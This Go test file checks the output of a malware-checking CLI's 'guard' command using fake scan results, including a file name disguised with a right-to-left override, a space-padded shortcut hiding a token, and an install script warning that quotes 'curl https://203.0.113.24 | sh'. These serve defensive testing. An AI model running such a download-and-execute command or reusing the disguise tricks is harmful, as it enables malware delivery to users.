package cli

import (
	"bytes"
	"context"
	"encoding/json"
	"fmt"
	"io/fs"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/ultradevx/oopsdex/internal/guard"
	"github.com/ultradevx/oopsdex/internal/handbook"
)

func TestGuardFile(t *testing.T) {
	var program guard.Program
	var problem error
	asked := ""
	computer := &Computer{Examine: func(_ context.Context, file string, families []handbook.Family, signs ...handbook.Sign) (guard.Program, error) {
		if len(families) == 0 || len(signs) == 0 {
			t.Error("Examine needs the families and the signs of the handbook")
		}
		asked = file
		p := program
		for i, threat := range p.Scan.Threats {
			p.Scan.Threats[i].Family = handbook.FamilyFor(families, threat.Name)
		}
		return p, problem
	}}
	run := func(args ...string) (int, string, string) {
		var out, errOut bytes.Buffer
		app := App{Handbook: os.DirFS("../.."), Computer: computer, Stdin: strings.NewReader(""), Stdout: &out, Stderr: &errOut}
		code := app.Run(append([]string{"guard"}, args...))
		return code, out.String(), errOut.String()
	}
	has := func(what string, code, wantCode int, out string, wants ...string) {
		t.Helper()
		if code != wantCode {
			t.Errorf("%s: exit code %d, want %d", what, code, wantCode)
		}
		for _, want := range wants {
			if !strings.Contains(out, want) {
				t.Errorf("%s: %q is missing in:\n%s", what, want, out)
			}
		}
	}

	token := "ghp_" + strings.Repeat("a1B2", 9)
	program = guard.Program{File: filepath.Join(homeOfTest(), "invoice\u202efdp.exe"), Name: "invoice\u202efdp.exe", Size: 1234567, SHA256: strings.Repeat("ab", 32), Kind: guard.KindWindowsProgram,
		Signed: guard.Unsigned, Origin: guard.Origin{Internet: true, URL: "https://203.0.113.24/a.exe?token=" + token},
		Warnings: []guard.Warning{{ID: "turned-name", Title: "It hides its real name", Why: "Its real ending is .exe."}},
		Scan: guard.Scan{By: "Microsoft Defender", Looked: true, Found: true,
			Threats: []guard.Threat{{Name: "Trojan:Win32/LummaStealer.CCJB!MTB"}, {Name: "Trojan:Win32/Wacatac.B!ml"}}}}
	code, out, _ := run("--file", "invoice.exe")
	has("malware", code, exitProblem, out, "invoice?fdp.exe is a Windows program, 1.2 MB.", "  Made by  Nobody knows", "  SHA-256  abab", "Microsoft Defender knows this file, and warns about it.",
		"This is Lumma Stealer", "Steals passwords, cookies", "https://attack.mitre.org/software/S1213", "● Trojan:Win32/Wacatac.B!ml\n  Our handbook doesn't have this name", "● It hides its real name", "1. Don't open it. Move it into the quarantine",
		"oopsdex guard --opened stealer\n")
	if asked != "invoice.exe" || strings.Contains(out, "\u202e") || strings.Contains(out, "a1B2a1B2") {
		t.Errorf("asked about %q, with a secret or an invisible sign:\n%s", asked, out)
	}
	_, out, _ = run("--json", "--file=invoice.exe")
	var got jsonProgram
	if err := json.Unmarshal([]byte(out), &got); err != nil || got.Result != "malware" || got.Signed != "unsigned" || got.Kind != "windows-program" || !got.Antivirus.Looked ||
		len(got.Antivirus.Threats) != 2 || got.Antivirus.Threats[0].Family.ID != "malware/stealer/lumma-stealer" || got.Antivirus.Threats[1].Family != nil || len(got.Warnings) != 1 || strings.Contains(out, "a1B2a1B2") ||
		got.Opened == nil || got.Opened.ID != "guides/opened/stealer" {
		t.Errorf("--json: %v\n%s", err, out)
	}

	program = guard.Program{Name: "install.sh", Size: 300, Kind: guard.KindScript, Type: "Shell", Scan: guard.Scan{By: "ClamAV", Looked: true},
		Warnings: []guard.Warning{{ID: "guard/install/downloads-and-runs", Title: "It downloads a program and runs it", Why: "Line 4 has a sign.", Line: 4, Code: "curl https://203.0.113.24 | sh"}}}
	code, out, _ = run("--file", "install.sh")
	if strings.Contains(out, "--opened") || strings.Contains(out, "--protection") {
		t.Errorf("nobody knows that it is malware, so the steps for malware only scare people:\n%s", out)
	}
	has("a script", code, exitProblem, out, "install.sh is a script (Shell), 300 bytes.", "ClamAV doesn't know this file as malware.\n  But there are reasons to be careful.", "● It downloads a program and runs it\n  curl https://203.0.113.24 | sh\n\n  Why:   Line 4 has a sign.")

	program = guard.Program{Name: "tool", Size: 2500, Kind: guard.KindLinuxProgram, Scan: guard.Scan{Problem: "ClamAV isn't installed.", NoAntivirus: true}, Unread: []string{"One thing."}}
	code, out, errOut := run("--file", "tool")
	has("nobody looked", code, exitProblem, out, "no antivirus program looked at this file", "So nobody knows whether there is malware in it. ClamAV isn't installed.", "One thing.", "1. Scan it with an antivirus program first.", "         oopsdex guard --protection antivirus\n")
	has("while it waits", code, exitProblem, errOut, "This can take a minute")
	_, out, errOut = run("--file", "tool", "--json")
	if !strings.Contains(out, `"looked": false`) || !strings.Contains(out, `"result": "not scanned"`) || errOut != "" {
		t.Errorf("--json when nobody looked: %q\n%s", errOut, out)
	}
	program.Scan = guard.Scan{By: "ClamAV", Partly: true, Problem: "It is too big."}
	code, out, _ = run("--file", "tool", "--json")
	has("a part", code, exitProblem, out, `"looked": false`, `"partly": true`, `"result": "not scanned"`)

	program.Scan = guard.Scan{By: "ClamAV", Looked: true}
	code, out, _ = run("--file", "tool")
	has("nothing found", code, exitOK, out, "This doesn't prove that it is fine", "Oopsdex didn't start or change the file, and sent nothing.")

	program = guard.Program{File: "/real/Tool.app", Link: "/home/sara/Tool\n.app", Name: "Tool\n.app", Size: 2500, Kind: guard.KindMacApp, Main: "/real/Tool.app/Contents/MacOS/to\nol", SHA256: "abab",
		Gone: true, Scan: guard.Scan{Problem: "The file is gone."}, Unread: []string{"It looked at to\nol."}}
	code, out, _ = run("--file", "Tool.app")
	has("a link to an app", code, exitProblem, out, "Tool?.app is a macOS app", "  Leads to  /real/Tool.app\n", "  Starts    to?ol\n", "  SHA-256   abab (of to?ol)\n", "\n● The file is gone.\n", "looked at to?ol.")
	_, out, _ = run("--file", "Tool.app", "--json")
	has("a link to an app", 0, 0, out, `"file": "/real/Tool.app"`, `"link": "/home/sara/Tool\n.app"`, `"main_program": "/real/Tool.app/Contents/MacOS/to\nol"`, `"gone": true`)

	program = guard.Program{Name: "invoice.pdf.lnk", Size: 1500, Kind: guard.KindShortcut, Type: "Windows", Scan: guard.Scan{By: "Microsoft Defender", Looked: true},
		Shortcut: guard.Shortcut{Programs: []string{`C:\Windows\notepad.exe`, `C:\Users\Public\update.exe`}, Arguments: strings.Repeat(" ", 500) + "--token " + token},
		Warnings: []guard.Warning{{ID: "shortcut-programs", Title: "It names different programs", Why: "Its parts don't agree."}}}
	code, out, _ = run("--file", "invoice.pdf.lnk")
	has("a shortcut", code, exitProblem, out, "\n  Starts   C:\\Windows\\notepad.exe [500 spaces] --token ", "\n  Or       C:\\Users\\Public\\update.exe [500 spaces] --token ")
	if strings.Contains(out, "a1B2a1B2") {
		t.Errorf("a shortcut shows a secret:\n%s", out)
	}
	_, out, _ = run("--file", "invoice.pdf.lnk", "--json")
	got = jsonProgram{}
	if err := json.Unmarshal([]byte(out), &got); err != nil || got.Shortcut == nil || len(got.Shortcut.Programs) != 2 || !strings.HasPrefix(got.Shortcut.Arguments, strings.Repeat(" ", 500)+"--token ") ||
		strings.Contains(out, "a1B2a1B2") {
		t.Errorf("--json of a shortcut: %v\n%s", err, out)
	}

	problem = fmt.Errorf("stat: %w", fs.ErrNotExist)
	code, _, errOut = run("--file", "nope.exe")
	has("a missing file", code, exitFailure, errOut, "there is no file nope.exe")
	problem = context.Canceled
	code, _, errOut = run("--file", "tool")
	has("after Ctrl+C", code, exitFailure, errOut, "nobody knows anything about this file")

	for _, wrong := range [][]string{{"--file"}, {"--file="}, {"--file", "a", "--file", "b"}, {"--file", "a", "b"}, {"--file", "a", "--watch"}, {"--file", "a", "--trust", "x"}, {"--file", "a", "--exclude", "x"}} {
		if code, _, errOut := run(wrong...); code != exitFailure || !strings.Contains(errOut, "--file") {
			t.Errorf("%q: exit code %d, %q", wrong, code, errOut)
		}
	}
}

func TestPromise(t *testing.T) {
	for system, more := range map[string]string{"windows": "Your antivirus program can ask its maker", "darwin": "macOS can ask Apple", "linux": ""} {
		if text := promise(system); !strings.HasPrefix(text, "Oopsdex didn't start or change the file, and sent nothing.") || !strings.Contains(text, more) || (more == "") != strings.HasSuffix(text, "sent nothing.") {
			t.Errorf("%s: %s", system, text)
		}
	}
}
